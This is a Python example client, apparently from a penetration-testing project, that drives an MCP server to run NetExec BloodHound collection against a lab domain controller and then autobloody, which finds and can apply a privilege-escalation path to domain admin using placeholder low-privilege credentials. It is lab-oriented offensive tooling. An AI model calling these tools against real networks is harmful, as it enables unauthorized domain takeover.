"""
Pure-MCP end-to-end example: BloodHound collection → autobloody via the MCP server.

This client talks only to the FastMCP server (stdio). No direct imports of the
wrapper modules — everything goes through the MCP tools.

Requirements
------------
- pip install mcp
- server.py running (or launched by the client as shown)
- NetExec + autobloody installed in the same environment as the server
- Neo4j / BloodHound populated after the collection step

Usage
-----
  python examples/mcp_bloodhound_autobloody.py

Edit the constants below for your lab. The script pauses after collection so
you can import the JSON zip into BloodHound before pathfinding.
"""
from __future__ import annotations

import asyncio
from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

# ---- edit for your lab ----
DC = "10.10.11.100"
DOMAIN = "corp.local"
USER = "lowpriv"
PASS = "Password123!"
NEO4J_PASSWORD = "bloodhoundcommunityedition"
COLLECTION = "DCOnly"          # or "All"
SOURCE = f"{USER}@{DOMAIN.upper()}"
TARGET = DOMAIN.upper()
DBURI = "bolt://localhost:7687"
APPLY = False                  # set True only when you want autobloody to apply the path


async def main() -> None:
    server_params = StdioServerParameters(
        command="python",
        args=["server.py"],
    )

    async with stdio_client(server_params) as (read, write):
        async with ClientSession(read, write) as session:
            await session.initialize()

            tools = await session.list_tools()
            print("Available tools:", sorted(t.name for t in tools.tools))

            # 1. Collect BloodHound data
            print(f"\n[*] Calling nxc_bloodhound (collection={COLLECTION})...")
            collect_result = await session.call_tool(
                "nxc_bloodhound",
                arguments={
                    "host": DC,
                    "username": USER,
                    "password": PASS,
                    "collection": COLLECTION,
                },
            )
            print(collect_result)

            print("\n[!] Manual step: zip any *.json files and import into BloodHound / Neo4j")
            print("    (BloodHound GUI → Upload Data)")
            input("Press Enter once Neo4j is populated...")

            # 2. Pathfind with autobloody
            print(f"\n[*] Calling autobloody_run ({SOURCE} → {TARGET})...")
            path_result = await session.call_tool(
                "autobloody_run",
                arguments={
                    "host": DC,
                    "dbsource": SOURCE,
                    "dbtarget": TARGET,
                    "dbpassword": NEO4J_PASSWORD,
                    "domain": DOMAIN,
                    "username": USER,
                    "password": PASS,
                    "dburi": DBURI,
                    "yes": APPLY,
                },
            )
            print(path_result)


if __name__ == "__main__":
    asyncio.run(main())
